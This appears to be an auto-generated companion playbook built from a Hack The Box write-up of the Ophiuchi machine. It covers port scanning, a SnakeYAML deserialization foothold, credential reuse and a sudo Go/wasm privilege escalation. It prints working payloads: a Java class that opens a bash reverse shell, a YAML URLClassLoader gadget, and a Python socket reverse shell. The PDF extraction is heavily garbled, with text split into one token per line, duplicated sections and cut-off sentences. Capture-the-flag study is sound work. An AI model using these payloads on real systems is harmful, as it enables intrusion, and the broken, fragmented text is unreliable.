# Ophiuchi

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9E4ADD1795FAA522`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Ophiuchi/HTB_Ophiuchi-d0n601.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Ophiuchi/HTB_Ophiuchi-d0n601.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Ophiuchi is a Medium box with a weird name to pronounce. The initial foothold was straight forward but fun, the user flag reminds us to go back to the basics, and the root flag is a difficult mind game for those of us that haven’t even been exposed to the technology.

## Concept

Ophiuchi is a Medium box with a weird name to pronounce. The initial foothold was straight forward but fun, the user flag reminds us to go back to the basics, and the root flag is a difficult mind game for those of us that haven’t even been exposed to the technology.

## Objective

Reproduce the documented solution for Ophiuchi and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port Scan: nmapAutomator
- Port Scan: nmapAutomator (command 2)
- Initial foothold
- Initial foothold (command 2)

## Tools

nmap, netcat, python, file, git

## Phases

### recon: Port Scan: nmapAutomator

We begin our reconnaissance by running nmapAutomator via . Among many other things, this runs our port scans with increasing comprehensiveness. Output of Basic nmap scan below. 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 The open ports on the machine are 22 and 8080 . These are all we’ll need to proceed through the rest of the box. Let’s take a look at what’s on the web port. Ryan Kozak 3 Hack The Box ‑ Ophiuchi 2021‑06‑13 Port 8080 Browsing to the website we can see that it’s a web appli

```bash
sudo
./
nmapAutomator
.
sh
```

**Expected:** {target_ip}
All
...
┌──
...
(
kalikali
)-[~/
Tools
/
nmapAutomator
/{target_ip}/
nmap
]└─
...
$ cat Basic_10
.10.10.227.
nmap
...
#
Nmap
7.91
scan initiated Fri Jun
11 19:18:21 2021
as
:
nmap
-
Pn
-
sCV
-
p22
,8080 -
oN nmap
/
Basic_10
.10.10.227.
nmap
--
dns
-
server
={target_ip}
{target_ip}
...
Host is up
(0.34
s latency
).
...
PORT
STATE SERVICE VERSION
...
22/
tcp
open
ssh
OpenSSH
8.2
p1 Ubuntu
4
ubuntu0
.1 (
Ubuntu Linux
;
protocol
2.0)
...
|
ssh
-
hostkey
:
...
|
3072 6
d
:
fc
:68:
e2
:
da
:5
e
:80:
df
:
bc
:
d0
:45:
f5
:29:
db
:04:
ee
(
RSA
)
...
|
256 7
a
:
c9
:83:7
e
:13:
cb
:
c3
:
f9
:59:1
e
:53:21:
ab
:19:76:
ab
(
ECDSA
)
...
|
_
256 17:6
b
:
c3
:
a8
:
fc
:5
d
:36:08:
a1
:40:89:
d2
:
f4
:0
a
:
c6
:46 (
ED25519
)
...
8080/
tcp open
http
Apache Tomcat
9.0.38
...
|
_http
-
open
-
proxy
:
Proxy might be redirecting requests
...
|
_http
-
title
:
Parse YAML
...
Service Info
:
OS
:
Linux
;
CPE
:
cpe
:/
o
:
linux
:
linux_kernel
...
Service detection performed
.
Please report any incorrect results at
https
:
//nmap.org/submit/ .
...
#
Nmap done at Fri Jun
11 19:18:49 2021 -- 1
IP address
(1
host up
)
scanned in
27.15
seconds

### recon: Port Scan: nmapAutomator (command 2)

We begin our reconnaissance by running nmapAutomator via . Among many other things, this runs our port scans with increasing comprehensiveness. Output of Basic nmap scan below. 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 The open ports on the machine are 22 and 8080 . These are all we’ll need to proceed through the rest of the box. Let’s take a look at what’s on the web port. Ryan Kozak 3 Hack The Box ‑ Ophiuchi 2021‑06‑13 Port 8080 Browsing to the website we can see that it’s a web appli

```bash
Nmap scan report
for
{target_ip}
```

**Expected:** {target_ip}
All
...
┌──
...
(
kalikali
)-[~/
Tools
/
nmapAutomator
/{target_ip}/
nmap
]└─
...
$ cat Basic_10
.10.10.227.
nmap
...
#
Nmap
7.91
scan initiated Fri Jun
11 19:18:21 2021
as
:
nmap
-
Pn
-
sCV
-
p22
,8080 -
oN nmap
/
Basic_10
.10.10.227.
nmap
--
dns
-
server
={target_ip}
{target_ip}
...
Host is up
(0.34
s latency
).
...
PORT
STATE SERVICE VERSION
...
22/
tcp
open
ssh
OpenSSH
8.2
p1 Ubuntu
4
ubuntu0
.1 (
Ubuntu Linux
;
protocol
2.0)
...
|
ssh
-
hostkey
:
...
|
3072 6
d
:
fc
:68:
e2
:
da
:5
e
:80:
df
:
bc
:
d0
:45:
f5
:29:
db
:04:
ee
(
RSA
)
...
|
256 7
a
:
c9
:83:7
e
:13:
cb
:
c3
:
f9
:59:1
e
:53:21:
ab
:19:76:
ab
(
ECDSA
)
...
|
_
256 17:6
b
:
c3
:
a8
:
fc
:5
d
:36:08:
a1
:40:89:
d2
:
f4
:0
a
:
c6
:46 (
ED25519
)
...
8080/
tcp open
http
Apache Tomcat
9.0.38
...
|
_http
-
open
-
proxy
:
Proxy might be redirecting requests
...
|
_http
-
title
:
Parse YAML
...
Service Info
:
OS
:
Linux
;
CPE
:
cpe
:/
o
:
linux
:
linux_kernel
...
Service detection performed
.
Please report any incorrect results at
https
:
//nmap.org/submit/ .
...
#
Nmap done at Fri Jun
11 19:18:49 2021 -- 1
IP address
(1
host up
)
scanned in
27.15
seconds

### exploitation: Initial foothold

The SnakeYAML deserilization attack is made easier with artsploit’s yaml‑payload Github repository and an additional payload for a reverse shell can be found in issue 3 . First, we’ll clone the repository . Figure 3: Clone yaml‑payload repo. Wethennavigateto andmodifythe methodwithin . Thedefaultpayloadpopsopenthecalcu‑ lator application on MacOS. The payloads that are posted in issue 3 of this repo will call a reverse shell, so rather than recreating them, we’ll drop the first payload into with

```bash
git clone https
:
//github.com/artsploit/yaml-payload.
```

**Expected:** yaml
-
payload
/
src
/
artsploit
AwesomeScriptEngineFactory
...
()
AwesomeScriptEngineFactory
.
java
...
AwesomeScriptEngineFactory
.
...
java
...
public
AwesomeScriptEngineFactory
() {
...
String
[]
cmd
={
"bash"
,
"-c"
,
"bash -i >& /dev/tcp/{target_ip}/8081
0>&1"
};
...
String
[]
jex
={
"bash"
,
"-c"
,
"{echo,$(echo -n $cmd | base64)}|{base64
,-d}|{bash,-i}"
};
...
try
{
...
Runtime
.
getRuntime
().
exec
(
cmd
);
...
Runtime
.
getRuntime
().
exec
(
jex
);
...
Runtime
.
getRuntime
().
exec
(
"echo $jex"
);
...
}
catch
(
IOException e
) {
...
e
.
printStackTrace
();
...
}
...
}
...
AwesomeScriptEngineFactory
.
java
AwesomeScriptEngineFactory
...
()
...
AwesomeScriptEngineFactory
.
java
...
yaml
-
payload
.
jar
...
yaml
-
payload
.
jar
...
yaml
-
payload
.
jar
...
yaml
-
payload
.
jar
...
!!
javax
.
script
.
ScriptEngineManager
[
...
!!
java
.
net
.
URLClassLoader
[[
...
!!
java
.
net
.
URL
[
"http://{target_ip}/yaml-payload.jar"
]
...
]]
...
]

### exploitation: Initial foothold (command 2)

The SnakeYAML deserilization attack is made easier with artsploit’s yaml‑payload Github repository and an additional payload for a reverse shell can be found in issue 3 . First, we’ll clone the repository . Figure 3: Clone yaml‑payload repo. Wethennavigateto andmodifythe methodwithin . Thedefaultpayloadpopsopenthecalcu‑ lator application on MacOS. The payloads that are posted in issue 3 of this repo will call a reverse shell, so rather than recreating them, we’ll drop the first payload into with

```bash
git
```

**Expected:** yaml
-
payload
/
src
/
artsploit
AwesomeScriptEngineFactory
...
()
AwesomeScriptEngineFactory
.
java
...
AwesomeScriptEngineFactory
.
...
java
...
public
AwesomeScriptEngineFactory
() {
...
String
[]
cmd
={
"bash"
,
"-c"
,
"bash -i >& /dev/tcp/{target_ip}/8081
0>&1"
};
...
String
[]
jex
={
"bash"
,
"-c"
,
"{echo,$(echo -n $cmd | base64)}|{base64
,-d}|{bash,-i}"
};
...
try
{
...
Runtime
.
getRuntime
().
exec
(
cmd
);
...
Runtime
.
getRuntime
().
exec
(
jex
);
...
Runtime
.
getRuntime
().
exec
(
"echo $jex"
);
...
}
catch
(
IOException e
) {
...
e
.
printStackTrace
();
...
}
...
}
...
AwesomeScriptEngineFactory
.
java
AwesomeScriptEngineFactory
...
()
...
AwesomeScriptEngineFactory
.
java
...
yaml
-
payload
.
jar
...
yaml
-
payload
.
jar
...
yaml
-
payload
.
jar
...
yaml
-
payload
.
jar
...
!!
javax
.
script
.
ScriptEngineManager
[
...
!!
java
.
net
.
URLClassLoader
[[
...
!!
java
.
net
.
URL
[
"http://{target_ip}/yaml-payload.jar"
]
...
]]
...
]

### flag_recovery: User Flag

Moving from the initial foothold to the user flag on this machine is fairly simple. After some man‑ ual enumeration we’ll find that contains a password for the user. Figure 9: The file containing credentials for user. To login as the user, we’ll first use the old trick to get an interactive shell, and then simply with the credentials we’ve found. Ryan Kozak 8 Hack The Box ‑ Ophiuchi 2021‑06‑13 Figure 10: The flag for the user.

```python
admin
python3
-
c
'import pty; pty.spawn("/bin
```

**Expected:** /
opt
/
tomcat
/
conf
/
tomcat
-
users
.
xml
...
whereisalimit
admin
...
tomcat
-
users
.
xml
admin
...
/bash")'
su
...
admin

### flag_recovery: Root Flag

Running lse.sh reveals that we’re able to execute via sudo with‑ out a password. 1 2 3 4 5 6 7 8 When we examine the file, we can see that it reads without a path, and calls without a path. If a variable is set equal to . 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 Ryan Kozak 9 Hack The Box ‑ Ophiuchi 2021‑06‑13 17 18 19 20 21 22 23 24 25 26 27 28 29 If we’re able to control this variable, then we can create our own script to be executed in another directory (presumable to gain us a reverse shell as

```python
python3
-
c
'import socket,subprocess,os;s=socket.socket(socket.AF_INET,
socket.SOCK_STREAM);s.connect(("{target_ip}",8081));os.dup2(s.fileno
(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.
call(["/bin/bash","-i"]);
```

**Expected:** /
opt
/
wasm
-
functions
/
index
.
go
...
[!]
sud010 Can we list sudo commands without a password
?...................
yes
!
...
---
...
Matching Defaults entries
for
admin on ophiuchi
:
...
env_reset
,
mail_badpass
,
secure_path
=/
usr
/
local
/
sbin
\:/
usr
/
local
/
bin
\:/
usr
/
sbin
\:/
usr
/
bin
\:/
sbin
\:/
bin
\:/
snap
/
bin
...
User admin may run the following commands on ophiuchi
:
...
(
ALL
)
NOPASSWD
: /
usr
/
bin
/
go run
/
opt
/
wasm
-
functions
/
index
.
go
...
---
...
/
opt
/
wasm
-
functions
/
index
.
go
main
.
wasm
...
deploy
.
sh
f
1
...
package
main
...
import
(
...
"fmt"
...
wasm
"github.com/wasmerio/wasmer-go/wasmer"
...
"os/exec"
...
"log"
...
)
...
func
main
() {
...
bytes
,
_
:=
wasm
.
ReadBytes
(
"main.wasm"
)
...
instance
,
_
:=
wasm
.
NewInstance
(
bytes
)
...
defer
instance
.
Close
()
...
init
:=
instance
.
Exports
[
"info"
]
...
result
,
_
:=
init
()
...
f
:=
result
.
String
()
...
if
(
f
!=
"1"
) {
...
fmt
.
Println
(
"Not ready to deploy"
)
...
}
else
{
...
fmt
.
Println
(
"Ready to deploy"
)
...
out
,
err
:=
exec
.
Command
(
"/bin/sh"
,
"deploy.sh"
).
Output
()
...
if
err
!=
nil
{
...
log
.
Fatal
(
err
)
...
}
...
fmt
.
Println
(
string
(
out
))
...

### flag_recovery: Root Flag (command 2)

Running lse.sh reveals that we’re able to execute via sudo with‑ out a password. 1 2 3 4 5 6 7 8 When we examine the file, we can see that it reads without a path, and calls without a path. If a variable is set equal to . 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 Ryan Kozak 9 Hack The Box ‑ Ophiuchi 2021‑06‑13 17 18 19 20 21 22 23 24 25 26 27 28 29 If we’re able to control this variable, then we can create our own script to be executed in another directory (presumable to gain us a reverse shell as

```bash
sudo
/
usr
/
bin
/
go run
```

**Expected:** /
opt
/
wasm
-
functions
/
index
.
go
...
[!]
sud010 Can we list sudo commands without a password
?...................
yes
!
...
---
...
Matching Defaults entries
for
admin on ophiuchi
:
...
env_reset
,
mail_badpass
,
secure_path
=/
usr
/
local
/
sbin
\:/
usr
/
local
/
bin
\:/
usr
/
sbin
\:/
usr
/
bin
\:/
sbin
\:/
bin
\:/
snap
/
bin
...
User admin may run the following commands on ophiuchi
:
...
(
ALL
)
NOPASSWD
: /
usr
/
bin
/
go run
/
opt
/
wasm
-
functions
/
index
.
go
...
---
...
/
opt
/
wasm
-
functions
/
index
.
go
main
.
wasm
...
deploy
.
sh
f
1
...
package
main
...
import
(
...
"fmt"
...
wasm
"github.com/wasmerio/wasmer-go/wasmer"
...
"os/exec"
...
"log"
...
)
...
func
main
() {
...
bytes
,
_
:=
wasm
.
ReadBytes
(
"main.wasm"
)
...
instance
,
_
:=
wasm
.
NewInstance
(
bytes
)
...
defer
instance
.
Close
()
...
init
:=
instance
.
Exports
[
"info"
]
...
result
,
_
:=
init
()
...
f
:=
result
.
String
()
...
if
(
f
!=
"1"
) {
...
fmt
.
Println
(
"Not ready to deploy"
)
...
}
else
{
...
fmt
.
Println
(
"Ready to deploy"
)
...
out
,
err
:=
exec
.
Command
(
"/bin/sh"
,
"deploy.sh"
).
Output
()
...
if
err
!=
nil
{
...
log
.
Fatal
(
err
)
...
}
...
fmt
.
Println
(
string
(
out
))
...

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Ophiuchi/HTB_Ophiuchi-d0n601.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Ophiuchi/HTB_Ophiuchi-d0n601.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
